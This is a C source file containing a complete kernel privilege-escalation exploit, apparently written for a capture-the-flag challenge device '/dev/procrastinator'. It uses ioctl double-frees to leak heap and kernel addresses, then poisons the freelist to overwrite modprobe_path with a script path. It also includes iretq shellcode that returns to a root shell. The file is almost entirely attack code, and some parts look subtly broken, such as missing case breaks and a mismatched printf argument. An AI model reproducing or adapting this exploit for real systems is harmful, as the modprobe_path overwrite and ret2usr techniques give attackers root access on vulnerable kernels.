#define _GNU_SOURCE
#include "procrastinators.h"

typedef uint8_t u8;
typedef uint16_t u16;
typedef uint32_t u32;
typedef uint64_t u64;

typedef int8_t i8;
typedef int16_t i16;
typedef int32_t i32;
typedef int64_t i64;

#define DEBUG
#ifdef DEBUG
#define errExit(msg)        \
    do                      \
    {                       \
        perror(msg);        \
        exit(EXIT_FAILURE); \
    } while (0)
#define WAIT()                \
    do                        \
    {                         \
        puts("[WAITING...]"); \
        getchar();            \
    } while (0)

#define logOK(msg, ...) dprintf(2, "[+] " msg "\n", ##__VA_ARGS__);
#define logInfo(msg, ...) dprintf(2, "[*] " msg "\n", ##__VA_ARGS__);
#define logErr(msg, ...) dprintf(2, "[!] " msg "\n", ##__VA_ARGS__);
#else
#define errExit(...) \
    do               \
    {                \
    } while (0)

#define WAIT(...) errExit(...)
#define logOK(...) errExit(...)
#define logInfo(...) errExit(...)
#define logErr(...) errExit(...)
#endif

u64 user_ip;
u64 user_cs;
u64 user_rflags;
u64 user_sp;
u64 user_ss;

void get_shell()
{
    if (getuid())
    {
        errExit("NO ROOT");
    }
    logOK("Rooted!");
    char *argv[] = {"/bin/sh", NULL};
    char *envp[] = {NULL};
    execve(argv[0], argv, envp);
}

void save_state()
{
    __asm__(
        ".intel_syntax noprefix;"
        "mov user_cs, cs;"
        "mov user_ss, ss;"
        "mov user_sp, rsp;"
        "pushf;"
        "pop user_rflags;"
        ".att_syntax;"
        );
    user_ip = (u64)get_shell + 5;
    logInfo("Saved user state");
}

void shellcode()
{
    __asm__(
        ".intel_syntax noprefix;"
        "swapgs;"
        "mov r15, user_ss;"
        "push r15;"
        "mov r15, user_sp;"
        "push r15;"
        "mov r15, user_rflags;"
        "push r15;"
        "mov r15, user_cs;"
        "push r15;"
        "mov r15, user_ip;"
        "push r15;"
        "iretq;"
        ".att_syntax;"
        );
}

void pin_cpu(int cpu_num)
{
    cpu_set_t cpu_set;
    CPU_ZERO(&cpu_set);
    CPU_SET(cpu_num, &cpu_set);
    if (sched_setaffinity(syscall(SYS_gettid), sizeof(cpu_set_t), &cpu_set) != 0)
        errExit("sched_setaffinity failed");
    logOK("Process pinned to CPU %d", cpu_num);
    return;
}

#define dev "/dev/procrastinator"

i64 global_fd;
u64 modprobe_addr = 0x1d486e0;
u64 kernel_base = 0x1d0c868;

void open_device()
{
    global_fd = open(dev, O_RDWR);
    if (global_fd < 0)
        errExit("open failed");
    logOK("Device opened: %d", global_fd);
    return;
}

int procr_alloc(i64 index, i64 length)
{
    procrastinator_cmd cmd;
    cmd.index = index;
    cmd.length = length;
    cmd.user_data = NULL;
    if (ioctl(global_fd, ALLOC, &cmd) < 0)
        errExit("ioctl(ALLOC) failed");
    logOK("Allocated chunk %ld of size %ld", index, length);
    return 0;
}

int procr_edit(i64 index, char *data)
{
    procrastinator_cmd cmd;
    cmd.index = index;
    cmd.length = 0;
    cmd.user_data = data;
    if (ioctl(global_fd, EDIT, &cmd) < 0)
        errExit("ioctl(EDIT) failed");
    logOK("Edited chunk %ld with %ld bytes", index);
    return 0;
}

int procr_get(i64 index, char *buffer)
{
    procrastinator_cmd cmd;
    cmd.index = index;
    cmd.length = 0;
    cmd.user_data = buffer;
    if (ioctl(global_fd, GET, &cmd) < 0)
        errExit("ioctl(GET) failed");
    logOK("Got chunk %ld", index);
    return 0;
}

int procr_free(i64 index)
{
    procrastinator_cmd cmd;
    cmd.index = index;
    cmd.length = 0;
    cmd.user_data = NULL;
    if (ioctl(global_fd, FREE, &cmd) < 0)
        errExit("ioctl(FREE) failed");
    logOK("Freed chunk %ld", index);
    return 0;
}

void log_hex(u64 * buffer, int len)
{
    for (int i = 0; i < len / 8; i++)
        printf("buff[%d]: %p\n", i, buffer[i]);
    printf("\n");
}

u64 leaked = 0;

void get_kern_base()
{
    printf("Input leaked R09: ");
    u64 leaked_r9 = 0;
    scanf("%lx", &leaked_r9);
    kernel_base = leaked_r9 - kernel_base;
    modprobe_addr = kernel_base + modprobe_addr;
    logOK("Kernel base: %p", kernel_base);
    logOK("modprobe_path addr: %p", modprobe_addr);
}

int menu()
{
    puts("1. Corrupt");
    puts("2. Exploit");
    puts("3. Exit");
    printf("Choice: ");
    int choice = 0;
    scanf("%d", &choice);
    return choice;
}

void setup()
{
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
}

int main(int argc, char **argv, char **envp)
{
    setup();
    open_device();
    pin_cpu(0);
    u64 * result = NULL;
    printf("Size of Heap struct: %ld - %x\n", sizeof(Heap), sizeof(Heap));
    switch(menu()){
        case 1: 
            procr_alloc(0, 0x101);
            procr_free(0);
            procr_free(0);
            result = calloc(1, 0x101);
            procr_get(0, result);
            log_hex(result, 0x100);
            logOK("Leaked heap: %p", result[2]);
            result[2] = 0xdeadbeef;
            procr_edit(0, result);
            procr_alloc(1, 0x100);
            procr_alloc(2, 0x100);
        case 2:
            procr_free(1);
            procr_free(1);
            result = calloc(1, 0x101);
            procr_get(1, result);
            for (int i = 0; i < 4; i++)
            {
                procr_alloc(1, 0x100);
                procr_edit(1, result);
            }
            procr_alloc(1, 0x100);
            procr_alloc(2, 0x100);
            procr_free(1);
            procr_free(2);
            procr_get(2, result);
            printf("Leaked heap: %p\n", result[2]);
            getchar();
            get_kern_base();
            procr_edit(1, result);
            result[2] += 0x140;
            result[0] = modprobe_addr;
            procr_edit(2, result);
            getchar();
            procr_alloc(0, 0x100);
            procr_alloc(1, 0x10);
            result = "/home/ctf/chmodflag.sh\x00";
            procr_edit(1, result);
            getchar();
        default:
            logErr("Byte byte");
            exit(-1);
    }
}
